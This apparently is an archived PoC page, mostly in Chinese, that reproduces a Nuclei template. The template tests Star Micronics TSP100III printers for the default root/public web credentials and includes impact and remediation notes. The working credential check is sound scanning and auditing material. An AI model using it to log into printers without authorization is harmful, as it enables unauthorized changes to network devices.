---
title: 'star-printer-default-login: Star Micronics TSP100III Printer - Default Login'
cve: ''
severity: 中危
type: ''
vendor: starmicronics
product: tsp100iii
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/starmicronics/star-printer-default-login.yaml
biupoc_url: https://poc.biu.life/ti/QJdmvuVS71OOGf2dSYuUF9x7TVl6KRDdCheF-tZfH7nDcFCivAT2cN6MFn4QUfQJ_uxcRNL_WB8ah6O2G1TBYVlrYl4UbWrQiZqJAzkNd60bz5cSAfsy9PA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/starmicronics/star-printer-default-login.yaml
---

# star-printer-default-login: Star Micronics TSP100III Printer - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QJdmvuVS71OOGf2dSYuUF9x7TVl6KRDdCheF-tZfH7nDcFCivAT2cN6MFn4QUfQJ_uxcRNL_WB8ah6O2G1TBYVlrYl4UbWrQiZqJAzkNd60bz5cSAfsy9PA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：tsp100iii
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Star Micronics TSP100III printers may retain the default root/public credentials for their web configuration utility.

## PoC

```yaml
id: star-printer-default-login

info:
  name: Star Micronics TSP100III Printer - Default Login
  author: mr-pmillz
  severity: medium
  description: |
    Star Micronics TSP100III printers may retain the default root/public credentials for their web configuration utility.
  impact: |
    An attacker can access the printer's configuration utility and modify network settings.
  remediation: |
    Change the root account's default password and restrict access to the printer's configuration interface to trusted hosts.
  reference:
    - https://starmicronics.com/help-center/knowledge-base/how-to-assign-a-static-ip-address-to-an-ethernet-or-wi-fi-printer/
  classification:
    cwe-id: CWE-1392
  metadata:
    vendor: starmicronics
    product: tsp100iii
  tags: default-login,star,starmicronics,printer,tsp100iii

http:
  - raw:
      - |
        GET /html/main.htm HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - root
      password:
        - public
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "logged_in"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100faf1170a71e2d0bf9aaf1e3d45af0b7902ab60aa389ca2c66816707ac31d7713022100beaebff4db9f617b3daedba875d3bbddca6f563e20d9a40e9364e21ac3fcac63:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_star-printer-default-login-star-micronics-tsp100iii-printer-default-login.yaml`](../../pocs/2026/2026_star-printer-default-login-star-micronics-tsp100iii-printer-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/starmicronics/star-printer-default-login.yaml
